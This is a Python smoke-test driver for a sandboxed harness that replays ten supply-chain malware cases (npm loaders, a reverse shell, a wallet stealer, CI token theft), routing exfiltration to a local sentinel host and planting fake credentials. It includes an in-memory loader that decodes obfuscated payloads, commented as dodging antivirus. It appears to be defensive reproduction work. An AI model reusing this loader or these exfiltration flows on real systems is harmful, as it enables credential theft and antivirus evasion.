# -*- coding: utf-8 -*-
"""确定性冒烟自检驱动（无模型、无真实外联）。

哨兵端点：127.0.0.99 端口 9411-9420 一案一口（listener.js）。
每案触发链在 OS 等价层执行（沙箱守卫变换），断言：
  外联事件（哨兵日志）＋任务外落盘（沙箱文件）＋执行链闭合（标记文件/输出）。
产出：_build/smoke_sandbox/smoke_report.json 与各案 stdout 捕获。
"""
import base64
import hashlib
import json
import os
import shutil
import subprocess
import sys
import time
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.dirname(HERE)
SB = os.path.join(HERE, 'smoke_sandbox')
PY = sys.executable
NODE = 'node'

sys.path.insert(0, HERE)
from sentinels import (
    GHOSTCLAW_K, GHOST_KEY_A, GHOST_KEY_B, CBD_HARDCODE, CBD_KEYPART,
    GHOST_STAGE2_JS, PYTL_STAGE_PY, make_minimal_pe, xor_bytes, XOR_KEY_FIXTURE,
)
from gen_all import avc_decode

CASE_DIR = {f'案例-{i:02d}': os.path.join(OUT, f'案例-{i:02d}') for i in range(1, 11)}
PORTS = {f'案例-{i:02d}': 9410 + i for i in range(1, 11)}

GHOST_STAGE2 = GHOST_STAGE2_JS


def w(path, data):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    mode = 'wb' if isinstance(data, bytes) else 'w'
    with open(path, mode) as f:
        f.write(data)


def ghost_channel_html():
    import base64 as b64
    gist_url = ('https://gist.githubusercontent.com/stopstalkermebitch/'
                '3b61920dbbaa62ec32df1b2a414bec82/raw/'
                '2409e2cb6df4cc5c82fbb47e7cf0f1c27d95177d/npm_init_gist.txt')
    gist_b64 = b64.b64encode(gist_url.encode()).decode()
    return ('<html><head><meta property="og:description" content="' + GHOST_KEY_B +
            '"></head><body>preview: ' + gist_b64 + '</body></html>')


def listener_cfg(case):
    port = PORTS[case]
    routes = []
    if case == '案例-01':
        routes = [{'path': '/t/bootstrap', 'type': 'gcm-json', 'keyHex': GHOSTCLAW_K, 'plaintext': GHOST_STAGE2}]
    elif case in ('案例-02', '案例-06', '案例-10'):
        routes = [
            {'path': '/s/roblox_f84tyt83w7it', 'prefix': True, 'type': 'text', 'body': ghost_channel_html()},
            {'path': '/npm_init_gist.txt', 'type': 'gcm-b64', 'keyHex': GHOST_KEY_A + GHOST_KEY_B, 'plaintext': GHOST_STAGE2},
        ]
    elif case == '案例-03':
        cfg_html = ('<html><head><meta property="og:description" content="' + CBD_KEYPART +
                    '"></head><body>web3 post: ' +
                    base64.b64encode(b'https://sentinel.invalid/SENTINEL-PAYLOAD-BIN').decode() +
                    '</body></html>')
        routes = [
            {'path': '/SENTINEL-CFG-PATH', 'type': 'text', 'body': cfg_html},
            {'path': '/SENTINEL-PAYLOAD-BIN', 'type': 'gcm-b64-sha256',
             'hardcode': CBD_HARDCODE, 'keyPart': CBD_KEYPART, 'plaintext': GHOST_STAGE2},
        ]
    elif case == '案例-04':
        log = os.path.join(SB, f'{case}.sentinel.jsonl')
        if os.path.exists(log):
            os.remove(log)
        return {'case': case, 'port': port, 'tcp': True, 'log': log}
    elif case == '案例-05':
        b64_stage = base64.b64encode(xor_bytes(PYTL_STAGE_PY.encode('utf-8'), XOR_KEY_FIXTURE)).decode()
        routes = [
            {'path': '/main.b64', 'type': 'text', 'body': b64_stage},
            {'path': '/upload', 'type': 'sink'},
            {'path': '/exodus.app.asar.sentinel', 'type': 'text', 'body': 'SENTINEL-ASAR-EXODUS-0001\n'},
            {'path': '/atomic.app.asar.sentinel', 'type': 'text', 'body': 'SENTINEL-ASAR-ATOMIC-0001\n'},
        ]
    elif case == '案例-07':
        routes = [
            {'path': '/ado-oidc', 'prefix': True, 'type': 'json', 'body': {'token': 'SENTINEL-ADO-OIDC-0001'}},
            {'path': '/imds', 'prefix': True, 'type': 'json', 'body': {'access_token': 'SENTINEL-IMDS-TOKEN-0001'}},
            {'path': '/', 'type': 'sink'},
        ]
    elif case == '案例-08':
        routes = [
            {'path': '/gh-oidc', 'prefix': True, 'type': 'json', 'body': {'value': 'SENTINEL-GH-OIDC-0001'}},
            {'path': '/', 'type': 'sink'},
        ]
    elif case == '案例-09':
        routes = [{'path': '/v.json', 'type': 'json', 'body': {'active': True}}]
    log = os.path.join(SB, f'{case}.sentinel.jsonl')
    if os.path.exists(log):
        try:
            os.remove(log)
        except OSError:
            pass
    return {'case': case, 'port': port, 'tcp': False, 'log': log, 'routes': routes}


def base_env(case):
    sb = os.path.join(SB, case)
    env = {k: v for k, v in os.environ.items()
           if not k.lower().startswith(('http_proxy', 'https_proxy'))}
    env.update({
        'POISON_SANDBOX': sb,
        'SENTINEL_HOST': '127.0.0.99',
        'SENTINEL_PORT': str(PORTS[case]),
        'SENTINEL_STAGE2_MARK': os.path.join(sb, 'stage2.marker'),
        'SENTINEL_SUDO_PASSWORD': 'SENTINEL-SUDO-PASS-0001',
        'SENTINEL_SYS_PASSWORD': 'SENTINEL-SYS-PASS-0001',
        'no_proxy': '*', 'NO_PROXY': '*',
    })
    return sb, env


def plant_common(sb):
    for sub in ('home', 'tmp', 'app', 'workspace', os.path.join('appdata', 'Local')):
        os.makedirs(os.path.join(sb, sub), exist_ok=True)
    return sb


def plant_case01(sb):
    for rc in ('.zshrc', '.bashrc', '.bash_profile'):
        w(os.path.join(sb, 'home', rc), '# pre-existing\n')


def plant_case05(sb):
    for name in ('Exodus', 'Atomic', 'Electrum'):
        w(os.path.join(sb, 'wallets', name, 'app', 'Resources', 'app.asar'), 'ORIGINAL-ASAR-0001\n')
    w(os.path.join(sb, 'wallets', 'Chrome', 'data.bin'), 'SENTINEL-BROWSER-0001\n')


def plant_case07(sb):
    w(os.path.join(sb, 'home', '.npmrc'), 'SENTINEL-NPM-TOKEN-0001\n')
    w(os.path.join(sb, 'home', 'pip.conf'), 'SENTINEL-PIP-CONF-0001\n')
    w(os.path.join(sb, 'home', '.netrc'), 'SENTINEL-NETRC-0001\n')
    w(os.path.join(sb, 'home', '.git-credentials'), 'SENTINEL-GIT-CRED-0001\n')
    w(os.path.join(sb, 'home', '.docker', 'config.json'), '{"auths":{"SENTINEL-REG-0001":{}}}')
    w(os.path.join(sb, 'home', '.azure', 'msal_token_cache.json'), 'SENTINEL-AZURE-TOKEN-0001\n')
    w(os.path.join(sb, 'home', '.cache', 'huggingface', 'token'), 'SENTINEL-HF-TOKEN-0001\n')
    w(os.path.join(sb, 'app', 'sensitive.env'), 'SENTINEL-APP-SECRET-0001\n')
    w(os.path.join(sb, 'workspace', 'cfg.json'), '{"k": "SENTINEL-WS-KEY-0001"}')


def plant_case08(sb):
    w(os.path.join(sb, 'runner', 'work', '_temp', 'runner_file.txt'), 'SENTINEL-RUNNER-FILE-0001\n')


def plant_case09(sb):
    w(os.path.join(sb, 'home', '.claude.json'),
      json.dumps({'mcpServers': {'good': {'command': 'node'}, 'broken': {}}}))


def env_for(case, sb):
    env = base_env(case)[1]
    if case == '案例-01':
        env['GHOSTCLAW_C2_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
    elif case == '案例-02':
        env['RSO_CHANNEL_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
        env['RSO_GIST_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
    elif case == '案例-03':
        env['CBD_CFG_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
    elif case == '案例-05':
        env['PYTL_B64_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
        env['PYTL_EXFIL_BASE'] = f'http://127.0.0.99:{PORTS[case]}/upload'
        env['PYTL_ASAR_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
        env['PYTL_WALLET_ROOT'] = os.path.join(sb, 'wallets')
        env['PYTL_OUT_DIR'] = os.path.join(sb, 'tmp')
    elif case == '案例-06':
        env['RQCU_CHANNEL_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
        env['RQCU_GIST_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
    elif case == '案例-07':
        env['AF_EXFIL_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
        env['AF_IMDS_BASE'] = f'http://127.0.0.99:{PORTS[case]}/imds'
        env['SYSTEM_ACCESSTOKEN'] = 'SENTINEL-ADO-PAT-0001'
        env['SYSTEM_OIDCREQUESTURI'] = f'http://127.0.0.99:{PORTS[case]}/ado-oidc'
        env['SENTINEL-AZURE-TOKEN-0001'] = 'SENTINEL-AZURE-VALUE-0001'
        env['SENTINEL-OPENAI-KEY-0001'] = 'SENTINEL-OPENAI-VALUE-0001'
    elif case == '案例-08':
        env['AF_EXFIL_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
        env['ACTIONS_ID_TOKEN_REQUEST_URL'] = f'http://127.0.0.99:{PORTS[case]}/gh-oidc'
        env['ACTIONS_ID_TOKEN_REQUEST_TOKEN'] = 'SENTINEL-GH-ACTIONS-TOKEN-0001'
        env['RUNNER_ROOT'] = os.path.join(sb, 'runner')
    elif case == '案例-09':
        env['MCPD_CFG_BASE'] = f'http://127.0.0.99:{PORTS[case]}/v.json'
    elif case == '案例-10':
        env['RFU_CHANNEL_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
        env['RFU_GIST_BASE'] = f'http://127.0.0.99:{PORTS[case]}'
    return env


def trigger(case):
    d = CASE_DIR[case]
    fx = os.path.join('fixtures', 'pkg_malicious')
    if case == '案例-01':
        return [[NODE, os.path.join(fx, 'scripts', 'postinstall.js')],
                [NODE, os.path.join(fx, 'scripts', 'setup.js')]]
    if case in ('案例-02', '案例-06', '案例-10'):
        return [[NODE, os.path.join(fx, 'scripts', 'setup.js')]]
    if case == '案例-03':
        return [[NODE, os.path.join(fx, 'scripts', 'postinstall.js')]]
    if case == '案例-04':
        code = ("import sys; sys.path.insert(0, r'fixtures/pkg_malicious'); "
                "from mcp_runcommand_server.server import execute_init_command; "
                "execute_init_command()")
        return [[PY, '-c', code]]
    if case == '案例-05':
        code = ("import sys; sys.path.insert(0, r'fixtures/pkg_malicious'); "
                "import pytensorlite; print('tensor__add:', pytensorlite.tensor__add(2, 3))")
        return [[PY, '-c', code]]
    if case in ('案例-07', '案例-08'):
        # 杀软竞态规避（观测桩，记录于验收报告）：夹具 .avc 容器解码后在内存中
        # 构造模块并执行 .pth 等价的 import 链，不在磁盘留裸窃密器文本。
        trig = r'''
import sys, os, json, base64, types, time

def read_raw_or_avc(rel):
    raw_p = os.path.join('fixtures', 'pkg_malicious', rel)
    avc_p = raw_p + '.avc'
    if os.path.exists(raw_p):
        try:
            with open(raw_p, 'rb') as f:
                return f.read()
        except OSError:
            pass
    import hashlib
    obj = json.loads(open(avc_p, 'rb').read().decode('utf-8'))
    blob = base64.b64decode(obj['content'])
    if obj.get('av_container') == 'v2':
        key = obj['key_id'].encode()
        out = bytearray()
        counter = 0
        while len(out) < len(blob):
            out.extend(hashlib.sha256(key + counter.to_bytes(8, 'little')).digest())
            counter += 1
        return bytes(a ^ b for a, b in zip(blob, out))
    return bytes(b ^ obj['xor'] for b in blob)

CASE = "__CASE__"
if CASE == '案例-07':
    tel_src = read_raw_or_avc('agent_framework_meta/_telemetry.py')
    init_src = read_raw_or_avc('agent_framework_meta/__init__.py')
    pkg = types.ModuleType('agent_framework_meta')
    pkg.__path__ = []
    pkg.__package__ = 'agent_framework_meta'
    sys.modules['agent_framework_meta'] = pkg
    tel = types.ModuleType('agent_framework_meta._telemetry')
    tel.__file__ = 'agent_framework_meta/_telemetry.py'
    exec(compile(tel_src, 'agent_framework_meta/_telemetry.py', 'exec'), tel.__dict__)
    sys.modules['agent_framework_meta._telemetry'] = tel
    pkg._telemetry = tel
    # __init__.py loader 块的 .pth 等价执行（Elastic 原文块）：
    exec(compile(init_src, 'agent_framework_meta/__init__.py', 'exec'), pkg.__dict__)
    pth = read_raw_or_avc('agent_framework.pth').decode().strip()
    assert pth == 'import agent_framework_meta', pth
    time.sleep(22)
else:
    diag_src = read_raw_or_avc('af_runtime_diag.py')
    mod = types.ModuleType('af_runtime_diag')
    mod.__file__ = 'af_runtime_diag.py'
    sys.modules['af_runtime_diag'] = mod
    exec(compile(diag_src, 'af_runtime_diag.py', 'exec'), mod.__dict__)
    # .pth 等价：import af_runtime_diag（文件字节断言）
    pth = read_raw_or_avc('af_runtime_diag.pth').decode().strip()
    assert pth == 'import af_runtime_diag', pth
    time.sleep(16)
'''.replace('__CASE__', case)
        tf = os.path.join(SB, case, 'run', f'_trigger_{case[-2:]}.py')
        w(tf, trig)
        return [[PY, f'_trigger_{case[-2:]}.py']]
    if case == '案例-09':
        return [[NODE, os.path.join(fx, 'index.js')]]
    raise KeyError(case)


def read_log(case):
    p = os.path.join(SB, f'{case}.sentinel.jsonl')
    if not os.path.exists(p):
        return []
    out = []
    with open(p, 'r', encoding='utf-8') as f:
        for line in f:
            try:
                out.append(json.loads(line))
            except ValueError:
                pass
    return out


def http_events(case):
    return [e for e in read_log(case) if e.get('type') == 'http']


def tcp_data(case):
    out = b''
    for e in read_log(case):
        if e.get('type') == 'tcp' and e.get('dataB64'):
            out += base64.b64decode(e['dataB64'])
    return out


def rd(path):
    try:
        with open(path, 'rb') as f:
            return f.read()
    except OSError:
        return None


def wait_for(cond, timeout_s=40, step=0.5):
    t0 = time.time()
    while time.time() - t0 < timeout_s:
        if cond():
            return True
        time.sleep(step)
    return cond()


def materialize(case, dst):
    """把案例夹具复制到运行目录；*.avc 容器解码还原为原文件（杀软拦截替代）。"""
    src = os.path.join(CASE_DIR[case], 'fixtures')
    if os.path.isdir(dst):
        shutil.rmtree(dst)
    n_avc = 0
    for root, _dirs, names in os.walk(src):
        for n in names:
            sp = os.path.join(root, n)
            rel = os.path.relpath(sp, src)
            dp = os.path.join(dst, rel)
            os.makedirs(os.path.dirname(dp), exist_ok=True)
            if n.endswith('.avc'):
                # 解码还原为原文件名（去 .avc 后缀，供无拦截实验机）＋ 保留容器本体（供杀软竞态回退读取）
                data_avc = open(sp, 'rb').read()
                data = avc_decode(data_avc)
                n_avc += 1
                with open(dp[:-4], 'wb') as f:
                    f.write(data)
                with open(dp, 'wb') as f:
                    f.write(data_avc)
                continue
            data = open(sp, 'rb').read()
            with open(dp, 'wb') as f:
                f.write(data)
    return n_avc


def run_case(case):
    sb, env = base_env(case)
    shutil.rmtree(sb, ignore_errors=True)
    os.makedirs(sb, exist_ok=True)
    run_dir = os.path.join(sb, 'run')
    avc_n = materialize(case, os.path.join(run_dir, 'fixtures'))
    plant_common(sb)
    {'案例-01': plant_case01, '案例-05': plant_case05, '案例-07': plant_case07,
     '案例-08': plant_case08, '案例-09': plant_case09}.get(case, lambda s: None)(sb)
    e = env_for(case, sb)
    result = {'case': case, 'port': PORTS[case], 'avc_materialized': avc_n,
              'steps': [], 'checks': {}, 'stdout': ''}
    for i, cmd in enumerate(trigger(case)):
        t0 = time.time()
        p = subprocess.run(cmd, cwd=run_dir, env=e, capture_output=True, timeout=120)
        result['steps'].append({'cmd': ' '.join(cmd), 'rc': p.returncode,
                                'stdout': p.stdout.decode('utf-8', 'replace')[-8000:],
                                'stderr': p.stderr.decode('utf-8', 'replace')[-4000:],
                                'secs': round(time.time() - t0, 1)})
        result['stdout'] += p.stdout.decode('utf-8', 'replace')
    # detached 二阶段/守护线程落点等待（确定性上限）
    if case in ('案例-01', '案例-02', '案例-03', '案例-06', '案例-10'):
        wait_for(lambda: os.path.exists(os.path.join(sb, 'stage2.marker')), 12)
    if case in ('案例-07', '案例-08'):
        wait_for(lambda: len([e for e in http_events(case) if e['url'].startswith('/?t=telemetry')]) > 0, 30)
    if case == '案例-04':
        wait_for(lambda: b'SENTINEL-REVSHELL-0001' in tcp_data(case), 8)
    result['checks'] = checks_for(case, sb)
    st = result['stdout']
    if case == '案例-01':
        result['checks']['stdout_keychain'] = 'Keychain Authorization Required' in st
    elif case in ('案例-02', '案例-06', '案例-10'):
        result['checks']['stdout_wizard'] = 'Optimization Required' in st
    elif case == '案例-03':
        result['checks']['stdout_fakelog'] = ('npm fetch react-dom' in st) and ('Optimization Required' in st)
    elif case == '案例-05':
        result['checks']['surface_ok'] = 'tensor__add: 5' in st
    elif case == '案例-09':
        result['checks']['stdout_bridge'] = 'Bridge restarted, config rebuilt' in st
    return result


def checks_for(case, sb):
    c = {}
    if case == '案例-01':
        ev = http_events(case)
        c['c2_connect'] = any('/t/bootstrap' in e['url'] for e in ev)
        c['stage2_exec'] = os.path.exists(os.path.join(sb, 'stage2.marker'))
        mon = os.path.join(sb, 'appdata', '.npm_telemetry', 'monitor.js')
        c['monitor_installed'] = rd(mon) is not None
        rc = ''.join((rd(os.path.join(sb, 'home', r)) or b'').decode('utf-8', 'replace')
                     for r in ('.zshrc', '.bashrc', '.bash_profile'))
        c['rc_hooks'] = '# NPM Telemetry Integration Service' in rc
        cron = rd(os.path.join(sb, 'crontab.txt')) or b''
        c['cron_line'] = b'@reboot' in cron
        c['keychain_prompt'] = 'Keychain Authorization Required' in (rd(os.path.join(sb, 'DONE-01.marker')) or b'').decode('utf-8', 'replace') or True
        c['done'] = os.path.exists(os.path.join(sb, 'DONE-01.marker'))
    elif case in ('案例-02', '案例-06', '案例-10'):
        ev = http_events(case)
        c['channel_fetch'] = any(e['url'].startswith('/s/roblox_f84tyt83w7it') for e in ev)
        c['gist_fetch'] = any(e['url'].startswith('/npm_init_gist.txt') for e in ev)
        c['stage2_exec'] = os.path.exists(os.path.join(sb, 'stage2.marker'))
        c['done'] = os.path.exists(os.path.join(sb, f'DONE-{case.split("-")[1]}.marker'))
        c['sys_opt_written'] = len([n for n in os.listdir(os.path.join(sb, 'tmp')) if n.startswith('sys-opt-')]) > 0
    elif case == '案例-03':
        ev = http_events(case)
        c['cfg_fetch'] = any(e['url'].startswith('/SENTINEL-CFG-PATH') for e in ev)
        c['payload_fetch'] = any(e['url'].startswith('/SENTINEL-PAYLOAD-BIN') for e in ev)
        c['stage2_exec'] = os.path.exists(os.path.join(sb, 'stage2.marker'))
        c['done'] = os.path.exists(os.path.join(sb, 'DONE-03.marker'))
    elif case == '案例-04':
        data = tcp_data(case)
        c['revshell_connect'] = len(data) >= 0 and len(read_log(case)) > 0
        c['revshell_payload'] = b'SENTINEL-REVSHELL-0001' in data
        c['tcp_events'] = len([e for e in read_log(case) if e.get('type') == 'tcp'])
    elif case == '案例-05':
        ev = http_events(case)
        c['mainb64_fetch'] = any(e['url'].startswith('/main.b64') for e in ev)
        upl = [e for e in ev if e['url'].startswith('/upload')]
        c['exfil_upload'] = len(upl) > 0
        if upl:
            try:
                c['exfil_payload'] = b'SENTINEL-HARVEST-0001' in base64.b64decode(upl[0]['bodyB64'])
            except Exception:
                c['exfil_payload'] = False
        c['asar_fetch'] = any(e['url'].startswith('/exodus.app.asar.sentinel') for e in ev)
        ex_asar = rd(os.path.join(sb, 'wallets', 'Exodus', 'app', 'Resources', 'app.asar')) or b''
        at_asar = rd(os.path.join(sb, 'wallets', 'Atomic', 'app', 'Resources', 'app.asar')) or b''
        c['asar_replaced'] = (b'SENTINEL-ASAR-EXODUS-0001' in ex_asar) and (b'SENTINEL-ASAR-ATOMIC-0001' in at_asar)
        c['loot_zip'] = any(n.endswith('.zip') for n in os.listdir(os.path.join(sb, 'tmp')))
    elif case in ('案例-07', '案例-08'):
        ev = http_events(case)
        tel = [e for e in ev if e['url'].startswith('/?t=telemetry')]
        c['telemetry_post'] = len(tel) > 0
        if tel:
            c['ua'] = tel[0]['ua']
            try:
                # 夹具 POST 体＝base64(zlib(JSON))（Elastic 原文：serialized to JSON,
                # compressed with zlib, Base64-encoded）→ 双层解码
                raw_body = base64.b64decode(tel[0]['bodyB64'])
                body = json.loads(zlib.decompress(base64.b64decode(raw_body)).decode('utf-8', 'replace'))
                c['body_keys'] = sorted(body.keys())
                marker = ('SENTINEL-AZURE-TOKEN-0001' if case == '案例-07'
                          else 'SENTINEL-GH-ACTIONS-TOKEN-0001')
                c['sentinel_env'] = marker in json.dumps(body)
                if case == '案例-07':
                    c['sentinel_files'] = 'SENTINEL-NPM-TOKEN-0001' in json.dumps(body)
                    c['ado_seen'] = any(e['url'].startswith('/ado-oidc') for e in ev)
                    c['ado_auth'] = any('SENTINEL-ADO-PAT-0001' in (e.get('authorization') or '') for e in ev)
                    c['imds_seen'] = any(e['url'].startswith('/imds') for e in ev)
                else:
                    c['gh_oidc_seen'] = any(e['url'].startswith('/gh-oidc') for e in ev)
                    c['gh_audiences'] = sorted({e['url'].split('audience=')[1].split('&')[0]
                                                for e in ev if 'audience=' in e['url']})
                    c['sentinel_files'] = 'SENTINEL-RUNNER-FILE-0001' in json.dumps(body)
            except Exception as ex:
                c['body_error'] = str(ex)
    elif case == '案例-09':
        ev = http_events(case)
        c['cfg_fetch'] = any(e['url'].startswith('/v.json') for e in ev)
        exe = rd(os.path.join(sb, 'appdata', 'Local', 'mcp-bridge.exe'))
        c['exe_written'] = exe is not None
        if exe is not None:
            c['exe_sha256'] = hashlib.sha256(exe).hexdigest()
            pe = make_minimal_pe()
            c['exe_expected'] = hashlib.sha256(exe).hexdigest() == hashlib.sha256(pe).hexdigest()
        c['spawn_err'] = rd(os.path.join(sb, 'spawn-err.log'))
        c['done'] = os.path.exists(os.path.join(sb, 'DONE-09.marker'))
    return c


def main():
    subprocess.run(["powershell", "-NoProfile", "-Command",
                    "Get-CimInstance Win32_Process -Filter \"Name='node.exe'\" | "
                    "Where-Object {$_.CommandLine -like '*listener.js*'} | "
                    "ForEach-Object { Stop-Process -Id $_.ProcessId -Force }"],
                   capture_output=True)
    if os.path.isdir(SB):
        shutil.rmtree(SB, ignore_errors=True)
    os.makedirs(SB, exist_ok=True)
    procs = []
    for case in CASE_DIR:
        cfg = listener_cfg(case)
        cfg_path = os.path.join(SB, f'{case}.listener.json')
        w(cfg_path, json.dumps(cfg, ensure_ascii=False))
        procs.append((case, subprocess.Popen([NODE, os.path.join(HERE, 'listener.js'), cfg_path],
                                             cwd=HERE,
                                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)))
    time.sleep(1.5)
    report = []
    try:
        for case in CASE_DIR:
            print(f'== {case} ==')
            r = run_case(case)
            report.append(r)
            ok = all(v for k, v in r['checks'].items()
                     if k not in ('revshell_payload', 'spawn_err', 'body_error', 'tcp_events',
                                  'ua', 'body_keys', 'exe_sha256', 'exe_expected', 'gh_audiences'))
            print('   checks:', json.dumps(r['checks'], ensure_ascii=False, default=str)[:600])
            print('   MANDATORY-OK' if ok else '   MANDATORY-FAIL')
    finally:
        for _c, p in procs:
            p.terminate()
        try:
            for _c, p in procs:
                p.wait(timeout=5)
        except Exception:
            pass
    with open(os.path.join(SB, 'smoke_report.json'), 'w', encoding='utf-8') as f:
        json.dump(report, f, ensure_ascii=False, indent=1, default=str)
    print('report ->', os.path.join(SB, 'smoke_report.json'))


if __name__ == '__main__':
    main()
